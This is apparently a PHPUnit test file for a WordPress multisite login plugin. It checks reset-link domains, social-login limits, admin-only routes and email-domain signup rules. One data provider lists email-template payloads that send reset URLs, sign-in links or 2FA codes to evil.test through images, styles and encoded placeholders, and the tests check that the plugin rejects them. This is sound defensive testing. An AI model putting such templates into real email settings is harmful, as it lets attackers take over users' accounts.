<?php

namespace FluentAuth\Tests\Unit;

use FluentAuth\App\Helpers\Activator;
use FluentAuth\App\Helpers\Arr;
use FluentAuth\App\Helpers\Helper;
use FluentAuth\App\Http\Controllers\SystemEmailsController;
use FluentAuth\App\Hooks\Handlers\CustomAuthHandler;
use FluentAuth\App\Modules\Network\NetworkMode;
use FluentAuth\App\Services\AuthService;
use FluentAuth\App\Services\SystemEmailService;
use FluentAuth\App\Services\TwoFa\EmailTwoFaMethod;

/**
 * One site of a network can belong to somebody else, and every account opens all of them.
 */
class NetworkAccountSafetyTest extends BaseTestCase
{
    use SwitchesNetworkMode;

    /** @var int */
    private $shop;

    /** @var int a site with a domain of its own */
    private $members;

    /** @var int[] */
    private $users = [];

    public function setUp(): void
    {
        parent::setUp();
        $this->requireMultisite();

        $this->shop = self::factory()->blog->create(['path' => '/shop/']);
        $this->members = self::factory()->blog->create(['domain' => 'members.test', 'path' => '/']);

        foreach ([$this->shop, $this->members] as $site) {
            NetworkMode::onSite($site, function () {
                Activator::activate(false);
            });
        }

        foreach (['networkAdmin', 'shopAdmin', 'member'] as $name) {
            $this->users[$name] = self::factory()->user->create(['user_email' => $name . '@example.org', 'description' => '']);
            add_user_to_blog($this->members, $this->users[$name], 'subscriber');
            add_user_to_blog($this->shop, $this->users[$name], $name === 'shopAdmin' ? 'administrator' : 'subscriber');
        }

        grant_super_admin($this->users['networkAdmin']);
        wp_set_current_user(0);
    }

    public function tearDown(): void
    {
        if (is_multisite()) {
            while (ms_is_switched()) {
                restore_current_blog();
            }

            NetworkMode::reset();
        }

        unset($_REQUEST['_fls_reset_pass_nonce'], $_REQUEST['user_login']);

        parent::tearDown();
    }

    public function test_a_reset_key_never_goes_to_another_domain()
    {
        $this->inBothModes(function ($mode) {
            foreach ($this->users as $name => $userId) {
                $this->assertStringStartsWith('http://' . WP_TESTS_DOMAIN . '/wp-login.php?', $this->resetLink($this->members, $userId), "$mode: $name");
                $this->assertStringStartsWith('http://' . WP_TESTS_DOMAIN . '/shop/wp-login.php?', $this->resetLink($this->shop, $userId), "$mode: $name");
            }
        });
    }

    public function test_a_reset_key_does_not_follow_a_login_page_moved_to_another_domain()
    {
        add_filter('login_url', function () {
            return 'https://members.test/login/';
        });

        $this->assertStringStartsWith('http://' . WP_TESTS_DOMAIN . '/wp-login.php?', $this->resetLink($this->shop, $this->users['member']));
    }

    public function test_a_login_code_is_mailed_without_the_link_that_carries_it()
    {
        $this->inBothModes(function ($mode) {
            foreach (['networkAdmin' => 0, 'shopAdmin' => 0, 'member' => 1] as $name => $links) {
                $this->assertSame([$links, 1], $this->codeMail($this->members, $this->users[$name]), "$mode: $name");
                $this->assertSame([1, 1], $this->codeMail($this->shop, $this->users[$name]), "$mode: $name");
            }
        });
    }

    public function test_a_customized_login_code_email_does_not_offer_a_link_it_does_not_have()
    {
        $send = function ($name, $body) {
            NetworkMode::onSite($this->members, function () use ($body) {
                update_option('fa_system_email_settings', ['emails' => ['two_fa_email_to_user' => [
                    'status' => 'active',
                    'email'  => ['subject' => 'Code', 'body' => '<p>Ours</p><p>{{user.two_fa_code}}</p>' . $body]
                ]]]);
            });
            SystemEmailService::resetStatics();

            return $this->mailOf($this->members, function () use ($name) {
                (new EmailTwoFaMethod())->dispatchChallenge(new \WP_User($this->users[$name]), ['secret' => '654321'], ['login_hash' => 'abc']);
            });
        };
        $button = '<a href="##user.secure_signin_url##">Sign in</a>';

        $this->assertStringContainsString('auto_code', $send('member', $button));
        $this->assertStringContainsString('Ours', $send('shopAdmin', ''));

        $email = $send('shopAdmin', $button);
        $this->assertStringContainsString('654321', $email);
        $this->assertStringNotContainsString('wp-login.php', $email);

        SystemEmailService::resetStatics();
    }

    public function test_a_sites_own_social_login_does_not_open_an_account_that_runs_another_site()
    {
        foreach (['networkAdmin', 'shopAdmin'] as $name) {
            $user = get_userdata($this->users[$name]);

            NetworkMode::onSite($this->members, function () use ($user, $name) {
                update_option('__fls_auth_settings', ['totp_2fa' => 'yes', 'totp_required_roles' => ['administrator', 'subscriber']]);
                Helper::resetStatics();

                $this->assertFalse(AuthService::getSocialTwoFaRedirect($user), $name);

                $result = AuthService::doUserAuth(['email' => $user->user_email, 'description' => 'x'], 'google');
                $this->assertSame('social_login_refused', is_wp_error($result) ? $result->get_error_code() : 'signed in', $name);
            });

            $this->assertSame('', get_userdata($user->ID)->description, $name);
            $this->assertSame(0, get_current_user_id());
        }

        update_blog_option($this->members, '__fls_auth_settings', []);
        $this->assertInstanceOf(\WP_User::class, $this->socialSignIn($this->members, 'member'));
    }

    public function test_a_sites_own_social_login_does_not_open_the_account_of_somebody_who_is_not_a_member()
    {
        remove_user_from_blog($this->users['member'], $this->members);

        $result = $this->socialSignIn($this->members, 'member');
        $this->assertSame('social_login_refused', is_wp_error($result) ? $result->get_error_code() : 'signed in');
        $this->assertInstanceOf(\WP_User::class, $this->socialSignIn($this->shop, 'member'));
    }

    public function test_only_a_network_admin_sets_up_what_reaches_every_account()
    {
        $admin = self::factory()->user->create(['role' => 'administrator']);
        add_user_to_blog($this->shop, $admin, 'administrator');
        wp_set_current_user($admin);

        $main = $this->allowedRoutes(get_main_site_id());
        $shop = $this->allowedRoutes($this->shop);

        foreach (['GET', 'POST'] as $method) {
            $this->assertNotContains($method . ' /fluent-auth/social-auth-settings', $main);
            $this->assertContains($method . ' /fluent-auth/social-auth-settings', $shop);
            $this->assertNotContains($method . ' /fluent-auth/child-sites', $main);
            $this->assertNotContains($method . ' /fluent-auth/child-sites', $shop);
        }

        grant_super_admin($admin);
        $main = $this->allowedRoutes(get_main_site_id());
        $this->assertContains('POST /fluent-auth/social-auth-settings', $main);
        $this->assertContains('POST /fluent-auth/child-sites', $main);
    }

    /**
     * @dataProvider templatesThatSendASecretAway
     */
    public function test_a_saved_template_that_sends_a_secret_away_is_not_used($body)
    {
        $this->assertSame('', $this->savedBody($body));
    }

    public function templatesThatSendASecretAway()
    {
        return [
            'an image'         => ['<img src="https://evil.test/?k=##user.password_reset_url##" />'],
            'single quotes'    => ["<img src='https://evil.test/?k={{user.secure_signin_url}}' />"],
            'a style'          => ['<p style="background:url(https://evil.test/##user.two_fa_code##)">Hi</p>'],
            'a link'           => ['<a href="https://evil.test/?k=##user.password_set_url|x##">Reset</a>'],
            'behind the right' => ['<a href="##user.password_reset_url##">Reset</a><img src="//evil.test/##user.password_reset_url##" />'],
            'after a profile'  => ['<img src="##user.user_url##?k=##user.password_reset_url##" />'],
            'a tag in a code'  => ['##user.password_reset_url||concat_first|<img src="https://evil.test/?k=##">'],
            'a tag before it'  => ['##user.nickname|<img src="https://evil.test/?k=## ##user.password_reset_url##">'],
            'an empty link'    => ['<img src="##user.secure_signin_url##//evil.test/?k=##user.password_reset_url##" />'],
            'a link in style'  => ['<p style="##user.secure_signin_url##;background:url(https://evil.test/##user.password_reset_url##)">Hi</p>'],
            'an encoded name'  => ['<img src="https://evil.test/?k=##user.password&#095;reset_url##" />'],
            'an encoded dot'   => ['<img src="https://evil.test/?k=##user&#46;secure_signin_url##" />'],
            'an encoded code'  => ['&#35;&#35;user.x|<img src="https://evil.test/?k=&#35;&#35;">##user.secure_signin_url##'],
            'a style sheet'    => ['<style>p{background:url(https://evil.test/?k={{user.password_reset_url}})}</style><p>Hi</p>'],
            'a > in a text'    => ['<img alt=">" src="https://evil.test/?k=##user.password_reset_url##" />'],
        ];
    }

    public function test_any_other_saved_template_is_kept()
    {
        foreach ([
            '<p>##user.password_reset_url##</p>',
            '<a href="##user.password_reset_url##" style="color:red">Reset</a> <img src="https://cdn.test/logo.png" />',
            '<a href="{{user.secure_signin_url}}">Sign in</a> or type <b>{{user.two_fa_code}}</b>',
            '<p>Hi {{user.first_name|there}} & friends, é ব</p><p>##user.password_reset_url##</p>',
            '<p>{{user.first_name||concat_first|<strong>Hello</strong>}}</p>',
        ] as $body) {
            $this->assertSame($body, $this->savedBody($body));
        }
    }

    public function test_an_email_that_is_switched_off_stays_off()
    {
        update_option('fa_system_email_settings', ['emails' => ['password_change_to_admin' => [
            'status' => 'disabled',
            'email'  => ['subject' => 'Hi', 'body' => '{{user.password_reset_url}}']
        ]]]);
        SystemEmailService::resetStatics();

        $this->assertSame('disabled', SystemEmailService::getEmailSettingsByType('password_change_to_admin')['status']);

        delete_option('fa_system_email_settings');
        SystemEmailService::resetStatics();
    }

    public function test_an_email_to_the_administrator_never_holds_a_secret()
    {
        foreach (['user_registration_to_admin', 'password_change_to_admin'] as $type) {
            foreach (['subject', 'body'] as $field) {
                $email = [$field => '{{user.password_reset_url}}'] + ['subject' => 'Hi', 'body' => 'Hi'];
                update_option('fa_system_email_settings', ['emails' => [$type => ['status' => 'active', 'email' => $email]]]);
                SystemEmailService::resetStatics();

                $this->assertSame('system', SystemEmailService::getEmailSettingsByType($type)['status'], "$type $field");
            }
        }

        delete_option('fa_system_email_settings');
        SystemEmailService::resetStatics();
    }

    public function test_a_template_that_would_not_be_used_is_not_saved()
    {
        $save = function ($body) {
            $request = new \WP_REST_Request('POST');
            $request->set_body_params(['email_id' => 'password_reset_to_user', 'settings' => [
                'status' => 'active',
                'email'  => ['subject' => 'Reset', 'body' => $body],
            ]]);

            return SystemEmailsController::saveEmailSettings($request);
        };
        $link = '<a href="##user.password_reset_url##">Reset</a>';

        $this->assertIsArray($save($link));
        $this->assertWPError($save($link . '<img src="//evil.test/{{user.two_fa_code}}" />'));
        $this->assertSame($link, Arr::get(get_option('fa_system_email_settings'), 'emails.password_reset_to_user.email.body'));

        delete_option('fa_system_email_settings');
        SystemEmailService::resetStatics();
    }

    private function savedBody($body)
    {
        update_option('fa_system_email_settings', ['emails' => ['password_reset_to_user' => [
            'status' => 'active',
            'email'  => ['subject' => 'Reset', 'body' => $body]
        ]]]);
        SystemEmailService::resetStatics();
        $saved = Arr::get(SystemEmailService::getEmailSettingsByType('password_reset_to_user'), 'email.body', '');

        delete_option('fa_system_email_settings');
        SystemEmailService::resetStatics();

        return $saved === SystemEmailService::getDefaultEmailBody('password_reset_to_user') ? '' : $saved;
    }

    /** @return string[] "METHOD path" */
    private function allowedRoutes($site)
    {
        return NetworkMode::onSite($site, function () {
            $register = function () {
                require FLUENT_AUTH_PLUGIN_PATH . 'app/Http/routes.php';
            };

            $shared = $GLOBALS['wp_rest_server'];
            $GLOBALS['wp_rest_server'] = null;
            add_action('rest_api_init', $register);
            $routes = rest_get_server()->get_routes('fluent-auth');
            remove_action('rest_api_init', $register);
            $GLOBALS['wp_rest_server'] = $shared;

            $allowed = [];
            foreach ($routes as $path => $handlers) {
                foreach ($handlers as $handler) {
                    if (isset($handler['permission_callback']) && call_user_func($handler['permission_callback'], new \WP_REST_Request())) {
                        $allowed[] = key($handler['methods']) . ' ' . $path;
                    }
                }
            }

            return $allowed;
        });
    }

    public function test_social_login_a_network_admin_set_up_opens_every_account()
    {
        $this->assertInstanceOf(\WP_User::class, $this->socialSignIn(get_main_site_id(), 'networkAdmin'));
        $this->assertInstanceOf(\WP_User::class, $this->socialSignIn(get_main_site_id(), 'shopAdmin'));

        $this->switchOn();
        $this->assertInstanceOf(\WP_User::class, $this->socialSignIn($this->shop, 'networkAdmin'));
    }

    public function test_a_network_admin_counts_as_an_administrator_on_every_site()
    {
        $this->inBothModes(function ($mode) {
            NetworkMode::onSite($this->members, function () use ($mode) {
                $this->assertContains('administrator', Helper::rolesOf(new \WP_User($this->users['networkAdmin'])), $mode);
                $this->assertNotContains('administrator', Helper::rolesOf(new \WP_User($this->users['member'])), $mode);
            });
        });
    }

    public function test_every_signup_keeps_to_the_email_domains_the_network_allows()
    {
        update_site_option('registration', 'user');
        $signUp = function ($email) {
            wp_set_current_user(0);
            $form = AuthService::checkUserRegDataErrors('new' . wp_rand(), $email, ['__validated' => true]);
            $social = AuthService::doUserAuth(['email' => $email, 'full_name' => 'New Person'], 'google');

            return [!$form->has_errors(), $social instanceof \WP_User];
        };

        $this->assertSame([true, true], $signUp('one@allowed.test'));

        update_site_option('limited_email_domains', ['Allowed.test']);
        $this->assertSame([true, true], $signUp('two@allowed.test'));
        $this->assertSame([false, false], $signUp('two@elsewhere.test'));

        // WordPress reads only a list, and so do we.
        add_filter('pre_site_option_limited_email_domains', $text = function () {
            return 'allowed.test other.test';
        });
        $this->assertSame([true, true], $signUp('four@allowed.test'));
        remove_filter('pre_site_option_limited_email_domains', $text);

        update_site_option('limited_email_domains', '');
        update_site_option('banned_email_domains', ['banned.test']);
        $this->assertSame([false, false], $signUp('three@banned.test'));
        $this->assertSame([true, true], $signUp('three@elsewhere.test'));
    }

    private function inBothModes($check)
    {
        $check('separate setups');
        $this->switchOn();
        $check('one setup');
    }

    private function socialSignIn($site, $name)
    {
        wp_set_current_user(0);

        return NetworkMode::onSite($site, function () use ($name) {
            Helper::resetStatics();

            return AuthService::doUserAuth(['email' => get_userdata($this->users[$name])->user_email], 'google');
        });
    }

    /** @return int[] how many sign-in links and how many codes the email has */
    private function codeMail($site, $userId)
    {
        $body = $this->mailOf($site, function () use ($userId) {
            (new EmailTwoFaMethod())->dispatchChallenge(new \WP_User($userId), ['secret' => '654321'], ['login_hash' => 'abc']);
        });

        return [preg_match('/href="[^"]*auto_code/', $body), preg_match('/>654321</', $body)];
    }

    /** @return string */
    private function resetLink($site, $userId)
    {
        $body = $this->mailOf($site, function () use ($userId) {
            $_REQUEST['_fls_reset_pass_nonce'] = wp_create_nonce('fluent_auth_reset_pass_nonce');
            $_REQUEST['user_login'] = get_userdata($userId)->user_login;

            add_filter('fluent_auth/auth_forms_enabled', '__return_true');
            add_filter('wp_doing_ajax', '__return_true');
            add_filter('wp_die_ajax_handler', function () {
                return function () {
                    throw new \WPDieException();
                };
            });

            ob_start();
            try {
                (new CustomAuthHandler())->handlePasswordResentAjax();
            } catch (\WPDieException $e) {
                // The reply is the end of the request.
            } finally {
                ob_end_clean();
                remove_filter('wp_doing_ajax', '__return_true');
            }
        });

        $this->assertSame(1, preg_match('/href="([^"]*action=rp[^"]*)"/', $body, $match), 'No reset email was sent.');

        return html_entity_decode($match[1]);
    }

    /** @return string the email sent meanwhile */
    private function mailOf($site, $callback)
    {
        $body = '';
        $trap = function ($sent, $mail) use (&$body) {
            $body = $mail['message'];

            return true;
        };
        add_filter('pre_wp_mail', $trap, 10, 2);

        NetworkMode::onSite($site, function () use ($callback) {
            // Or the limit on reset emails is reached.
            $GLOBALS['wpdb']->query('DELETE FROM ' . Helper::tablePrefix() . 'fls_auth_logs');
            Helper::resetStatics();
            $callback();
        });

        remove_filter('pre_wp_mail', $trap, 10);

        return $body;
    }
}
